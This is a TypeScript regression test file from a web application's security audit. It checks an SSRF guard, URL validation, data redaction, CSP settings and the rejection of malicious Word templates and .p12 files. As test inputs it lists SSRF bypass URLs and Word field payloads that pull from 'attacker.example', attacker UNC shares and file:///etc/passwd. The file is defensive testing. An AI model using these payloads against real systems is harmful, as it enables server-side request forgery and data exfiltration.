// SPDX-License-Identifier: AGPL-3.0-only
// Copyright (C) 2026 Leviora Studio
// Security audit round 2: pure regression checks (no database queries).
import "dotenv/config";
import { test } from "node:test";
import assert from "node:assert/strict";
import { readFile } from "node:fs/promises";
import { generateKeyPairSync } from "node:crypto";
import forge from "node-forge";
import { isCanonicalHost, isPublicHost, isSafeExternalUrl } from "../lib/url-guard";
import { isAllowedNextcloudUrl } from "../lib/nextcloud-config";
import { normalizeOrderIds, MAX_PERSONAL_ORDER_IDS } from "../lib/board-order";
import { looksLikePdf, withVerifySlot, VerifyBusyError } from "../lib/application-portal/verify";
import { publicDraftFromVersion } from "../lib/application-portal/versions";
import { isPublicStatusAttachment } from "../lib/public-status";
import { swaggerHtml, SWAGGER_CSP, serveSwaggerAsset, SWAGGER_INIT_FILE } from "../lib/swagger-ui";
import { inspectWordTemplate } from "../lib/meetings/word-template";
import { CertError, inspectP12Isolated, MAX_P12_ITERATIONS } from "../lib/cert";
import { unzipOffice, zip } from "../lib/zip";
import { wordTemplateFixture } from "./word-template-fixture";
import type { ApplicationItem, ApplicationVersion } from "../lib/db/schema";

test("ORL-R2-008: SSRF guard rejects trailing dots, reserved IPv6 and non-canonical IPv4", () => {
  for (const url of [
    "https://localhost./", "https://sub.localhost./", "https://db./", "https://db/",
    "https://[2::1]/", "https://[20::1]/", "https://[200::1]/", "https://[3::1]/",
    "https://[2002:7f00:1::1]/", "https://[2001::1]/", "https://[2001:db8::1]/", "https://[2001:2::1]/",
    "https://[::ffff:127.0.0.1]/", "https://[0:0:0:0:0:ffff:7f00:1]/", "https://[::1]/", "https://[fd00::1]/",
    "https://127.1/", "https://2130706433/", "https://0x7f000001/",
    "https://192.0.0.1/", "https://198.18.0.1/", "https://198.51.100.1/", "https://203.0.113.9/",
  ]) assert.equal(isSafeExternalUrl(url), false, url);
  for (const url of ["https://cloud.example.org/", "https://8.8.8.8/", "https://[2606:4700:4700::1111]/"])
    assert.equal(isSafeExternalUrl(url), true, url);
  // Direct host checks (SMTP) recognise uncompressed mapped IPv4 and reject numeric aliases.
  assert.equal(isPublicHost("0:0:0:0:0:ffff:8.8.8.8"), true);
  assert.equal(isPublicHost("0:0:0:0:0:ffff:10.0.0.1"), false);
  assert.equal(isCanonicalHost("134744072"), false);
  assert.equal(isCanonicalHost("0x08080808"), false);
  assert.equal(isCanonicalHost("smtp.example.org"), true);
});

test("ORL-R2-042: Nextcloud URLs must be https without credentials, query or fragment", () => {
  assert.equal(isAllowedNextcloudUrl("https://cloud.example.org/remote.php/dav"), true);
  for (const url of [
    "http://cloud.example.org/", "https://user:secret@cloud.example.org/", "https://cloud.example.org/?x=1",
    "https://cloud.example.org/#frag", "https://localhost./",
  ]) assert.equal(isAllowedNextcloudUrl(url), false, url);
});

test("ORL-R2-026: reorder input is deduplicated, typed and capped", () => {
  assert.deepEqual(normalizeOrderIds("1,2"), []);
  assert.deepEqual(normalizeOrderIds([3, 3, "4", 0, -1, 1.5, 2 ** 31, 5]), [3, 5]);
  assert.equal(normalizeOrderIds(Array.from({ length: 50_000 }, (_, i) => i + 1)).length, MAX_PERSONAL_ORDER_IDS);
});

test("ORL-R2-023: verification accepts only PDF headers and limits concurrency", async () => {
  assert.equal(looksLikePdf(Buffer.from("%PDF-1.7\n")), true);
  assert.equal(looksLikePdf(Buffer.from("PK\u0003\u0004not a pdf")), false);
  let release!: () => void;
  const gate = new Promise<void>((resolve) => { release = resolve; });
  // Öffentlich und intern je zwei Plätze, einer je Client bzw. Person – getrennt voneinander
  // (Runde 3, ORL-SEC-015; Runde 4, ORL-025: ein Client blockiert die öffentliche Prüfung nicht allein).
  const busy = [withVerifySlot("public", "ip:a", () => gate), withVerifySlot("internal", "user:1", () => gate), withVerifySlot("internal", "user:2", () => gate)];
  await assert.rejects(withVerifySlot("public", "ip:a", async () => "same client"), VerifyBusyError);
  busy.push(withVerifySlot("public", "ip:b", () => gate));
  await assert.rejects(withVerifySlot("public", "ip:c", async () => "third public"), VerifyBusyError);
  await assert.rejects(withVerifySlot("internal", "user:3", async () => "third internal"), VerifyBusyError);
  release();
  await Promise.all(busy);
  assert.equal(await withVerifySlot("public", "ip:a", async () => "free again"), "free again");
  const held = withVerifySlot("public", null, () => gate.then(() => new Promise<void>((resolve) => setTimeout(resolve, 20))));
  assert.equal(await withVerifySlot("internal", "user:1", async () => "internal unaffected"), "internal unaffected");
  await held;
});

test("ORL-R2-016: drafts started from a status link omit contact email and IBAN", () => {
  const version = {
    payload: {
      applicant: { name: "Synthetic Applicant", email: "applicant@example.invalid" },
      event: { title: "Event", date: "2026-12-01", place: "Hall", participants: 10, description: "" },
      payee: { holder: "Synthetic Applicant", iban: "DE02120300000000202051", bank: "Bank", reason: "Reason" },
    },
  } as unknown as ApplicationVersion;
  const items = [{ position: 0, label: "Item", requestedCents: 100, annex: "B", productName: null, productUrl: null, offers: [], offerReason: null }] as unknown as ApplicationItem[];
  const draft = publicDraftFromVersion(version, items);
  assert.equal(draft.applicant.email, "");
  assert.equal(draft.payee.iban, "");
  assert.equal(draft.applicant.name, "Synthetic Applicant");
  assert.equal(draft.payee.holder, "Synthetic Applicant");
  assert.ok(!JSON.stringify(draft).includes("DE02120300000000202051"));
});

test("ORL-R2-003: generated payment instructions are never public status attachments", () => {
  assert.equal(isPublicStatusAttachment({ kind: "other", uploadPurpose: null }), true);
  assert.equal(isPublicStatusAttachment({ kind: "other", uploadPurpose: "receipt" }), true);
  assert.equal(isPublicStatusAttachment({ kind: "finance_request", uploadPurpose: null }), true);
  assert.equal(isPublicStatusAttachment({ kind: "other", uploadPurpose: "instruction" }), false);
  assert.equal(isPublicStatusAttachment({ kind: "student_card", uploadPurpose: null }), false);
  assert.equal(isPublicStatusAttachment({ kind: "decision", uploadPurpose: null }), false);
});

test("ORL-R2-034: Swagger UI keeps no token in localStorage and runs under a strict CSP", async () => {
  const html = swaggerHtml({ title: "API <test>", specUrl: "/api/v1/openapi.json" });
  assert.doesNotMatch(html, /<script>(?!<\/script>)/, "no inline script");
  assert.match(html, /data-spec-url="\/api\/v1\/openapi.json"/);
  const init = await (await serveSwaggerAsset(SWAGGER_INIT_FILE)).text();
  assert.match(init, /persistAuthorization:\s*false/);
  assert.doesNotMatch(init, /persistAuthorization:\s*true/);
  assert.match(SWAGGER_CSP, /script-src 'self'/);
  const config = await readFile(new URL("../next.config.mjs", import.meta.url), "utf8");
  assert.ok(config.includes(SWAGGER_CSP), "next.config.mjs applies the same CSP to the docs routes");
});

test("ORL-R2-002: Word templates fail closed on quoted fields, deleted instructions and VML resources", () => {
  const source = unzipOffice(wordTemplateFixture());
  const withBody = (addition: string) => zip(source.map((file) => file.name === "word/document.xml"
    ? { ...file, data: Buffer.from(file.data.toString("utf8").replace("</w:body>", addition + "</w:body>")) }
    : file));
  const field = (instruction: string) => `<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText xml:space="preserve">${instruction}</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`;
  for (const addition of [
    field('"INCLUDETEXT" "https://attacker.example/x.docx"'),
    field("\\INCLUDEPICTURE file"),
    `<w:p><w:fldSimple w:instr='HYPERLINK "\\\\attacker\\share\\file"'/></w:p>`,
    `<w:p><w:fldSimple w:instr='HYPERLINK "file:///etc/passwd"'/></w:p>`,
    `<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:delInstrText>INCLUDETEXT "https://attacker.example/x"</w:delInstrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`,
    `<w:p><w:r><w:pict><v:shape xmlns:v="urn:schemas-microsoft-com:vml"><v:imagedata xmlns:o="urn:schemas-microsoft-com:office:office" o:href="file://attacker/share/a.png"/></v:shape></w:pict></w:r></w:p>`,
    `<w:p><w:r><w:pict><v:shape xmlns:v="urn:schemas-microsoft-com:vml"><v:fill src="https://attacker.example/a.png"/></v:shape></w:pict></w:r></w:p>`,
    `<w:p><w:r><w:pict><v:shape xmlns:v="urn:schemas-microsoft-com:vml"><v:stroke src="\\\\attacker\\share\\a.png"/></v:shape></w:pict></w:r></w:p>`,
  ]) assert.throws(() => inspectWordTemplate(withBody(addition)), /aktive Inhalte|extern/, addition);
  // Passive fields and safe hyperlinks remain allowed.
  assert.doesNotThrow(() => inspectWordTemplate(withBody(field(" PAGE "))));
  assert.doesNotThrow(() => inspectWordTemplate(withBody(`<w:p><w:fldSimple w:instr=' NUMPAGES '/></w:p>`)));
});

test("ORL-R2-001: .p12 files with excessive key-derivation iterations are rejected before deriving", { timeout: 120_000 }, async () => {
  const pair = generateKeyPairSync("rsa", { modulusLength: 2048 });
  const keys = {
    privateKey: forge.pki.privateKeyFromPem(pair.privateKey.export({ type: "pkcs1", format: "pem" }).toString()),
    publicKey: forge.pki.publicKeyFromPem(pair.publicKey.export({ type: "pkcs1", format: "pem" }).toString()),
  };
  const cert = forge.pki.createCertificate();
  cert.publicKey = keys.publicKey;
  cert.serialNumber = "01";
  cert.validity.notBefore = new Date(Date.now() - 86_400_000);
  cert.validity.notAfter = new Date(Date.now() + 86_400_000);
  const attrs = [{ name: "commonName", value: "Synthetic Test" }];
  cert.setSubject(attrs);
  cert.setIssuer(attrs);
  cert.sign(keys.privateKey, forge.md.sha256.create());
  const build = (count: number) => Buffer.from(forge.asn1.toDer(forge.pkcs12.toPkcs12Asn1(keys.privateKey, [cert], "pass", { algorithm: "3des", count })).getBytes(), "binary");
  assert.equal((await inspectP12Isolated(build(2048), "pass")).subjectCN, "Synthetic Test");
  const oversized = build(MAX_P12_ITERATIONS + 1);
  const started = Date.now();
  await assert.rejects(inspectP12Isolated(oversized, "pass"), CertError);
  assert.ok(Date.now() - started < 5_000, "rejected before the expensive derivation");
});
